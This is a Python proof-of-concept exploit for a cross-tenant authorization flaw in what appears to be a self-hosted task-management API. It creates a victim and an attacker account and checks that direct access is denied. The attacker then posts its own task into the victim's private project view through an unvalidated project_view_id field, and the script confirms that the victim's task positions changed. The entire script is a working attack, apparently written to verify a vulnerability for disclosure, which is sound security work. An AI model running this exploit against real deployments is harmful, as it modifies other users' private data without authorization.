#!/usr/bin/env python3
"""Cross-tenant write to another user's project view via POST /tasks/{id}/position
with an unvalidated body project_view_id (sibling of GHSA-569v-q83c-3j3g)."""
import json, sys, time, random, string, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(m, p, body=None, tok=None, _tries=8):
    for i in range(_tries):
        st, b = _req(m, p, body, tok)
        if st != 429:
            return st, b
        time.sleep(15)
    return st, b

def _req(m, p, body=None, tok=None):
    d = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + p, data=d, method=m)
    r.add_header("Content-Type", "application/json")
    if tok:
        r.add_header("Authorization", "Bearer " + tok)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, json.loads(resp.read() or b"null")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)

def user(name):
    pw = "Passw0rd!" + name
    st, b = req("POST", "/register", {"username": name, "email": name + "@example.com", "password": pw})
    if st not in (200, 201):
        fail("register %s: %s %s" % (name, st, b))
    st, b = req("POST", "/login", {"username": name, "password": pw})
    if st != 200:
        fail("login %s: %s %s" % (name, st, b))
    return b["token"]

def view_tasks(pid, vid, tok):
    st, b = req("GET", "/projects/%d/views/%d/tasks" % (pid, vid), tok=tok)
    if st != 200:
        fail("victim cannot list own view: %s %s" % (st, b))
    return {t["id"]: t["position"] for t in b}

def main():
    sfx = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
    victim = user("victim" + sfx)
    attacker = user("attacker" + sfx)

    # Victim: private project with three tasks in the list view
    st, vp = req("PUT", "/projects", {"title": "victim private"}, victim)
    if st != 201: fail("create victim project %s %s" % (st, vp))
    st, views = req("GET", "/projects/%d/views" % vp["id"], tok=victim)
    if st != 200: fail("victim views %s" % st)
    vview = [v for v in views if v["view_kind"] == "list"][0]["id"]
    for t in ("A", "B", "C"):
        st, b = req("PUT", "/projects/%d/tasks" % vp["id"], {"title": t}, victim)
        if st != 201: fail("victim task %s %s" % (st, b))
    before = view_tasks(vp["id"], vview, victim)
    print("victim view %d positions before: %s" % (vview, before))

    # Attacker: own project + own task
    st, ap = req("PUT", "/projects", {"title": "attacker"}, attacker)
    if st != 201: fail("attacker project %s" % st)
    st, at = req("PUT", "/projects/%d/tasks" % ap["id"], {"title": "x"}, attacker)
    if st != 201: fail("attacker task %s" % st)

    # Controls: attacker has no access to the victim's project / view / tasks
    victim_task = max(before, key=lambda k: before[k])
    c1 = req("GET", "/projects/%d/views/%d/tasks" % (vp["id"], vview), tok=attacker)[0]
    c2 = req("POST", "/projects/%d/views/%d" % (vp["id"], vview), {"title": "pwn"}, attacker)[0]
    c3 = req("POST", "/tasks/%d/position" % victim_task, {"project_view_id": vview, "position": 1}, attacker)[0]
    print("control: read victim view=%s, update victim view=%s, position victim task=%s" % (c1, c2, c3))
    if c1 != 403 or c2 != 403 or c3 != 403:
        fail("control did not deny access (expected 403s)")
    if view_tasks(vp["id"], vview, victim) != before:
        fail("control changed victim data")

    # Gap: attacker positions THEIR OWN task in the VICTIM's view, colliding with a victim task
    target_pos = before[victim_task]
    st, b = req("POST", "/tasks/%d/position" % at["id"],
                {"project_view_id": vview, "position": target_pos}, attacker)
    print("attacker POST /tasks/%d/position {project_view_id:%d} -> %s %s" % (at["id"], vview, st, b))
    if st != 200 or not isinstance(b, dict) or b.get("project_view_id") != vview:
        fail("write into victim view was rejected")

    after = view_tasks(vp["id"], vview, victim)
    print("victim view %d positions after:  %s" % (vview, after))
    if after.get(victim_task) == before[victim_task]:
        fail("victim task position unchanged")
    print("victim task %d position changed by attacker: %s -> %s"
          % (victim_task, before[victim_task], after[victim_task]))
    print("PROOF: OK")
    sys.exit(0)

if __name__ == "__main__":
    main()
